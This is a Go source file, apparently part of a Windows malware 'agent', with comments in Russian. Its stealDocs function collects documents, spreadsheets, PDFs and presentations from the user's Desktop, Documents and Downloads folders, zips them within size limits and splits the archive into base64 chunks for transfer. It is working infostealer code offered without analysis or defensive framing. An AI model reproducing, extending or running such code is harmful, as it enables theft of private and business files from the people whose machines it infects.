//go:build windows

package agent

// Документы пользователя: Desktop/Documents/Downloads, мелкие файлы нужных расширений в zip.
// Строго ограничено (объём/число), чтобы не тянуть гигабайты.

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"time"
)

var docExt = map[string]bool{
	".doc": true, ".docx": true, ".pdf": true, ".txt": true, ".rtf": true, ".odt": true,
	".xls": true, ".xlsx": true, ".csv": true, ".ppt": true, ".pptx": true, ".1c": true,
	".key": true, ".pages": true, ".numbers": true, ".md": false,
}

var (
	docMax     atomic.Int64 // всего, байт
	docMaxFile = int64(4 << 20)
	docMaxN    = 400
)

func init() { docMax.Store(30 << 20) }

type docEntry struct {
	path string
	size int64
}

// docFiles — отбор по каталогам с лимитами.
func docFiles() []docEntry {
	home := os.Getenv("USERPROFILE")
	if home == "" {
		return nil
	}
	var out []docEntry
	var total int64
	for _, sub := range []string{"Desktop", "Documents", "Downloads"} {
		if total > docMax.Load() || len(out) > docMaxN {
			break
		}
		root := filepath.Join(home, sub)
		_ = filepath.Walk(root, func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() || fi.Size() > docMaxFile || len(out) > docMaxN || total > docMax.Load() {
				return nil
			}
			if !docExt[strings.ToLower(filepath.Ext(p))] {
				return nil
			}
			out = append(out, docEntry{path: p, size: fi.Size()})
			total += fi.Size()
			return nil
		})
	}
	return out
}

// stealDocs — zip частями.
func stealDocs() ([]string, error) {
	files := docFiles()
	if len(files) == 0 {
		return nil, errors.New("документов не найдено")
	}
	home := os.Getenv("USERPROFILE")
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	now := time.Now()
	var bytesAll int64
	for _, f := range files {
		rel, _ := filepath.Rel(home, f.path)
		w, err := zw.CreateHeader(&zip.FileHeader{Name: filepath.ToSlash(rel), Method: zip.Deflate, Modified: now})
		if err != nil {
			continue
		}
		raw, err := os.ReadFile(f.path)
		if err != nil {
			continue
		}
		_, _ = w.Write(raw)
		bytesAll += int64(len(raw))
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	data := buf.Bytes()
	const part = 4 << 20
	meta, _ := json.Marshal(map[string]any{"name": "docs.zip", "files": len(files), "raw": bytesAll, "size": len(data)})
	parts := []string{string(meta)}
	for i := 0; i < len(data); i += part {
		end := i + part
		if end > len(data) {
			end = len(data)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(data[i:end]))
	}
	return parts, nil
}
